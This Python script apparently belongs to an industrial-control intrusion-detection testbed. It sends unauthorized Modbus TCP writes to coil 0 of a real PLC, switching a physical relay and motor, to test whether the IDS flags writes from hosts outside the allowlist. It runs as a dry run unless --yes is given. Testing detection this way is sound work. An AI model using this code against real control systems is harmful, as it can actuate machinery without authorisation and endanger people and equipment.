"""Unauthorized coil-0 write -- the baseline attack.

Writes directly to coil 0 (SSR_Control / %QX0.0) over Modbus TCP, exactly
like hmi/'s own control path -- the point is that Stage 1 can only tell this
apart from a legitimate command by WHO sent it (source IP in
`network.allowlist`) and WHERE it targets, never by the write itself looking
different on the wire. Run this from a host NOT in `network.allowlist`
(i.e. from the Kali attack laptop, not the IDS/HMI laptop) to actually
exercise that check once collectors/sniffer.py is verified working.

This physically switches the real SSR/motor. Requires --yes to do anything;
without it, prints what it would do and exits.

    python attack/unauthorized_write.py --state on
    python attack/unauthorized_write.py --state on --yes
    python attack/unauthorized_write.py --state toggle --count 3 --interval 2 --yes
"""
from __future__ import annotations

import argparse
import sys
import time

from lib import describe_failure, labelled_run, plc_client


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--state", choices=["on", "off", "toggle"], default="on",
                    help="coil state to write (toggle flips current state each rep)")
    p.add_argument("--count", type=int, default=1, help="number of writes to issue")
    p.add_argument("--interval", type=float, default=1.0, help="seconds between writes")
    p.add_argument("--yes", action="store_true",
                    help="actually write to the real PLC -- without this, dry-run only")
    return p.parse_args()


def main() -> int:
    args = parse_args()

    if not args.yes:
        print("DRY RUN -- would write coil 0 (SSR_Control) on the real PLC:")
        print(f"  state={args.state} count={args.count} interval={args.interval}s")
        print("Pass --yes to actually run this against the hardware.")
        return 0

    client, plc = plc_client()
    try:
        with labelled_run("unauthorized_write", params=vars(args)):
            current = None
            for i in range(args.count):
                if args.state == "toggle":
                    if current is None:
                        coil = client.read_coils(plc["coil_ssr"], count=1, device_id=plc["unit_id"])
                        current = bool(coil.bits[0]) if not coil.isError() else False
                    current = not current
                    target = current
                else:
                    target = args.state == "on"

                result = client.write_coil(plc["coil_ssr"], target, device_id=plc["unit_id"])
                ok = not result.isError()
                print(f"[{i + 1}/{args.count}] write coil0={target} -> {'ok' if ok else describe_failure(result)}")

                if i < args.count - 1:
                    time.sleep(args.interval)
    finally:
        client.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
